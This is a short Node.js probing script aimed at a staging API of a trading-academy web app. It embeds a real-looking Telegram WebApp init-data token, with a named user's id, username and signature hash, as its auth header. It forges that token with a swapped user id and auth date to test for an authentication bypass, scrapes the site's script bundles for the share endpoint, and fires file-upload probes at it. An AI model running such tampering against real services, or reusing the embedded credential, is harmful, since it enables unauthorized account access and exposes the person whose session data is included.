const ID = "query_id=AAGzIp0FAAAAALMinQUP8is1&user=%7B\"id\"%3A94184115%2C\"first_name\"%3A\"Andrey\"%2C\"last_name\"%3A\"\"%2C\"username\"%3A\"Andrey3160\"%2C\"language_code\"%3A\"en\"%2C\"is_premium\"%3Atrue%2C\"allows_write_to_pm\"%3Atrue%7D&auth_date=1723548093&hash=95df945b65e4ebd7f827643c449bb7c2904c2ea51e0e5c31ed914735a8f79ecf";
const B='https://academy.stage.stormtrade.dev';
const H={'Init-Data':ID,'user-agent':'Mozilla/5.0','accept':'application/json'};
const PNG=Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==','base64');
async function txt(tag,url,opts){try{const r=await fetch(url,opts);const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,500).replace(/\n/g,' '));return t;}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));return '';}}
async function up(tag,field,filename,extra,body){try{const fd=new FormData();fd.append(field,new Blob([PNG],{type:'image/png'}),filename);if(body)for(const k in body)fd.append(k,body[k]);const r=await fetch(B+'/api/v1/share'+(extra||''),{method:'POST',headers:{'Init-Data':ID,'user-agent':'Mozilla/5.0'},body:fd});const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,240).replace(/\n/g,' '));}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));}}
(async()=>{
 const c=await txt('course100',B+'/api/v1/courses/100',{headers:H});
 // true tamper: swap id and auth_date, keep hash
 let t=ID.replace('"id"%3A94184115','"id"%3A1').replace('%22id%22%3A94184115','%22id%22%3A1');
 t=t.replace('auth_date=1723548093','auth_date=1');
 await txt('tampered_profile',B+'/api/v1/profile',{headers:{'Init-Data':t,'user-agent':'Mozilla/5.0','accept':'application/json'}});
 // bundle spec
 const idx=await fetch(B+'/',{headers:{'user-agent':'Mozilla/5.0'}}).then(r=>r.text());
 const src=[...idx.matchAll(/src="(\.?\/?assets\/[^"]+\.js)"/g)].map(m=>m[1]);
 for(const s of src){const u=s.startsWith('http')?s:B+(s.startsWith('/')?'':'/')+s; const j=await fetch(u,{headers:{'user-agent':'Mozilla/5.0'}}).then(r=>r.text()).catch(()=>'');
  for(const kw of ['/api/v1/share','FormData','share']) {let i=j.indexOf(kw); if(i>=0){console.log('PROBE CTX',kw,u,'...',j.slice(Math.max(0,i-260),i+300).replace(/\n/g,' '));break;}}}
 await up('up_course_q','file','kuro.png','?courseId=100',null);
 await up('up_course_b','file','kuro.png','',{courseId:'100'});
 await up('up_fileName','file','kuro.png','',{fileName:'kuro.png'});
})();
